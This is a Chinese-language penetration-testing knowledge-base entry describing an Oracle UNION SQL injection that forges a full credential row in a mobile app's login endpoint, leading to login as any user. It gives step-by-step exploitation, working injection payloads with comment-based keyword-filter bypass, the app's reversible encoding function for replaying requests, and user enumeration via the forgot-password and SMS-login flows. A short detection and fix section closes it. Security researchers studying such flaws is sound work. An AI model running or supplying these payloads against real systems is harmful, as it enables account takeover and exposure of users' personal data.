---
id: web-generic-sqli-oracle-union-login-forge-row-type-mapped-password-probe
title: App 登录接口 Oracle UNION 注入伪造整行凭证：9 列类型对齐、按“弱密码”提示定位密码列，配合用户枚举与自有编码重放实现任意用户登录
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-union-login-forge-row-type-mapping-password-column-probe-encrypted-param
tags:
- web
- sqli
- oracle
- union
- auth-bypass
- login
- encrypted-param
- app-pentest
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V985
  verified_at: '2026-11-21T01:04:45+08:00'
  notes: 已对照原文核对：加密仅为三次Base64+固定串+反转的可逆编码、登录逻辑取行比较password、order by 9列、Oracle类型逐列对齐、密码列第4列（123→弱密码提示，Ceshi123@@@→登录成功）、忘记密码枚举+短信登录响应泄露staffInfo回填、最终payload均与原文及截图(11/12/14/23/24)一致，截图23显示最终注入登录成功；dedup与既有Oracle UNION枚举、UNION伪造登录卡相比，特有App可逆编码重放+业务提示判密码列+真实身份字段回填，判不同链保留；未在真实目标复测。
url: /docs/web/generic/sqli/web-generic-sqli-oracle-union-login-forge-row-type-mapped-password-probe/
draft: false
kb_aliases:
- App 登录 SQL 注入
- Oracle union 万能密码
- UNION 伪造整行登录
- 弱密码提示定位密码列
- 加密参数重加密注入
- userName 注入登录绕过
---

## 一句话结论

App 登录接口把 `userName` 直接拼进 Oracle SQL，而“参数加密”只是客户端可逆编码：用 App 自带的 `encryptData` 对注入明文重新编码即可投递。由于登录逻辑是“先按用户名查出整行、再拿该行 password 字段与提交口令比较”，攻击者用 `' union/**/select ... from dual-- ` 按 Oracle 类型对齐伪造 9 列整行、把密码列写成自己知道的值，就能以任意已知用户身份登录；再借忘记密码枚举用户名、借短信验证码登录响应泄露真实 staffInfo 填充身份列，即可拿到可正常进入后续流程的会话。

## 原理

- **“加密”只是可逆编码**：Jadx 解开 APK 后在 webview 的 `Common.js` 找到 `encryptData/decryptData`：`encryptByRule` 是去掉 `=` 的 Base64；`encryptData` 连续三次 Base64 后追加固定串 `desStringOne` 再 Base64，最后整串字符反转；`decryptData` 反向执行。全程没有密钥，服务端只是同样解码后把 JSON 字段拼进 SQL，因此“密文”不能阻止注入，攻击者可直接在 App 自带 JS 环境里解码任意请求、重编码任意 payload。
- **登录校验模型决定了 UNION 可行**：从响应差异推测后端先按 `userName` 执行 `select * from userinfo where username = '<userName>'`，再取结果行的 password 字段与请求里的 `passWord` 比较。密码不在 WHERE 条件里比较，意味着只要能控制“返回的那一行”，就能控制被比较的密码值——UNION 注入一整行即可。
- **Oracle UNION 的类型对齐**：Oracle 要求 UNION 两侧列数与数据类型兼容。先用 `order by` 得知 9 列；未知列用 `null` 占位；数字列写 `1`、字符列写 `'123'`，逐列测试直到不报类型错误。
- **用业务提示定位密码列**：把候选口令值依次放到不同列并让 `passWord` 与之相同：放到第 4 列（`1,'123','123','Ceshi123@@@','123','123','123','123',1`）且 `passWord=Ceshi123@@@` 时返回“登录成功”，说明第 4 列就是被比较的 password 字段；此前放 `'123'` 时返回“弱密码”，也反向印证密码列匹配成功。
- **关键字过滤绕过**：目标过滤了部分 SQL 关键字，用 `union/**/select/**/` 的内联注释把关键字断开即可；Oracle 补 `from dual-- ` 截断尾部。
- **身份字段必须真实才能走完客户端流程**：UNION 行里构造的假 username/staffId/mobile 虽然能过密码比较，但客户端拿到后解析登录资料时崩溃（文章截图为“程序出现异常”）。攻击者先通过“忘记密码”接口用字典判断用户名存在性（响应差异），再走“短信验证码登录”流程——该流程的响应（`resultCode 2701`）直接返回真实 `staffInfo`：username、staffId、email、tel、mobile、orgId 等；把这些真实值填进 UNION 行的对应列（含 imei 列），登录响应即恢复正常，可进入绑定 IMEI 等后续步骤。
- **最终 payload 形态**：`TEST\'union/**/select/**/<staffId>,\'Qwe123@@@\',\'<userName>\',\'Qwe123@@@\',\'<mobile>\',\'<mobile>\',\'<email>\',\'865166023309431\',<staffId> from dual -- `，`passWord=Qwe123@@@`。其中第 4 列仍为密码列，第 2/3/5-8 列对应客户端展示与后续流程需要的身份/联系方式字段。

## 触发条件

- 登录接口把 `userName`（或等价身份字段）拼入 SQL，且没有参数化/严格转义。
- 后端数据库为 Oracle（UNION 列类型强校验，本文的判列方法依赖该特性；MySQL 场景需换判列方式）。
- “参数加密”为客户端可逆编码，或可从 APP 中找到密钥/算法重算（本文为纯 Base64+反转，无密钥）。
- 登录逻辑是取行后比较密码字段，而不是在 SQL WHERE 中比较密码。
- 能通过业务响应区分“用户名不存在/密码错/弱密码/登录成功”，以便判列与枚举；已知目标用户名或其枚举渠道可用。
- 有真实用户信息可用于填充 UNION 行（本文来自忘记密码枚举 + 短信登录响应泄露），否则客户端在登录后处理资料阶段崩溃，拿不到可用会话。

## 利用步骤

1. Jadx 反编译 APK（无壳无混淆），搜索 `Encrypt/Decrypt` 关键字，定位 webview JS 的 `encryptData/decryptData`。
2. 在浏览器 console 复刻加解密函数，先对抓到的登录请求解密，确认 `params` 内为 JSON 明文。
3. 用 `userName=TEST'`、`TEST''`、`TEST'or'1'='1` 等测试注入；观察响应是否从异常变为正常，判断注入类型。
4. `order by` 测列数（本文 9 列）；构造 `TEST'union/**/select/**/null,null,...,null from dual-- ` 确认 UNION 可执行。
5. 逐列测试 Oracle 数据类型（数字/字符），得到类型布局。
6. 把候选口令依次放到各列，令 `passWord` 等于该值，按“弱密码/登录成功”提示定位密码列（本文第 4 列）。
7. 通过忘记密码接口对用户名做字典枚举（合法/非法用户响应长度或文案不同），得到一批真实用户名。
8. 对目标用户名走短信验证码登录，解密响应获取真实 staffInfo（staffId/username/mobile/email 等）。
9. 按类型布局与真实身份字段构造完整 UNION 行，密码列写 `Qwe123@@@`，`passWord` 也填 `Qwe123@@@`；用 `encryptData` 重加密后作为 `params` 提交。
10. 响应 `resultCode 1000/操作成功` 且返回正常登录资料即成功；随后按登录流程继续（本文进入绑定 IMEI 与人脸认证环节）。

## PoC

明文 payload 示例（放入登录 JSON 的 `userName`，`passWord` 与之配合）：

```json
{"userName":"TEST'union/**/select/**/null,null,null,null,null,null,null,null,null from dual-- ","passWord":"123456"}
```

```json
{"userName":"TEST'union/**/select/**/1,'123','123','Ceshi123@@@','123','123','123','123',1 from dual-- ","passWord":"Ceshi123@@@"}
```

真实用户信息填充版（`<...>` 为枚举所得）：

```json
{"userName":"TEST\\'union/**/select/**/<staffId>,\\'Qwe123@@@\\',\\'<userName>\\',\\'Qwe123@@@\\',\\'<mobile>\\',\\'<mobile>\\',\\'<email>\\',\\'865166023309431\\',<staffId> from dual -- ","passWord":"Qwe123@@@"}
```

编码函数（App 自带，用于重放）：

```javascript
function encryptByRule(content){ var reg=new RegExp('=','g'); var b=new Base64(); return b.encode(content).replace(reg,''); }
function encryptData(content){ var third=encryptByRule(encryptByRule(encryptByRule(content))+desStringOne); var postString=''; for(var i=0;i<third.length;i++){ postString+=third.charAt(third.length-i-1); } return postString; }
```

说明：请求体形如 `{"appKey":null,"appToken":"","encryption":"s","format":null,"method":"","params":"<encryptData(JSON)>","requestType":"1","session":null,"signMethod":"...","timestamp":...,"version":null}`。未在真实目标执行。

## 变体与关联

- **数据库变体**：MySQL/SQLite 下 UNION 类型约束较松，可直接 `union select 1,2,...` 或 `union select 'x','y'`；密码列定位仍可用“把值放到不同列观察成功提示”的方法。
- **加密变体**：若参数加密为真正的 AES/RSA，需先 Hook（Frida）或从 SO/JNI 提取密钥后再重加密，关联 `[[mobile-android-aes-random-key-hook-fixed-iv-decrypt]]`、`[[mobile-android-udid-3des-jni-key-hook-fixed-iv]]` 等；本文证明“自研 Base64+反转”只是混淆，不构成传输安全边界。
- **用户枚举变体**：忘记密码接口的响应差异、短信登录响应回显 staffInfo、注册接口重名提示等都能获得真实用户名/工号；关联 `[[mobile-android-sms-login-code-bruteforce-replay]]`（同短信登录面）与 `[[web-generic-sqli-login-union-forge-admin-known-md5]]`、`[[web-generic-sqli-union-salted-hash-universal-password]]`（同为 UNION 伪造登录行，但本文特有的是 Oracle 类型对齐、按业务提示判密码列与真实身份字段回填）。
- **关联卡**：本文登录成功后进入的绑定 IMEI 与活体环节，分别见 `[[web-generic-auth-login-resultcode-response-tamper-imei-binding]]`、`[[web-generic-auth-face-liveness-drop-request-empty-payload]]`。

## 检测与防御

- **修复**：所有 SQL 使用参数化查询/预编译，禁止把 `userName` 拼接进语句；密码比较在 SQL WHERE 中完成亦不能替代参数化（需同时修复登录模型）。
- **传输层认知**：客户端可逆“加密”不等于安全，禁止把 SQL 防护寄托在参数编码上；若要防篡改，应使用服务端可验证的签名/HMAC + 密钥保护，而不是纯客户端编码。
- **检测**：`userName` 等字段出现 `'`、`/**/`、`union`、`dual`、`--`、`order by` 等特征（先解码 `params` 再检测）；登录接口对同一账号出现“弱密码/成功”等异常状态切换；手机号/用户名在忘记密码接口被高频枚举。
- **加固**：统一错误文案与响应长度，降低用户名枚举与判列信号；登录失败次数限制与风控；最小权限数据库账号；WAF 仅作补充。
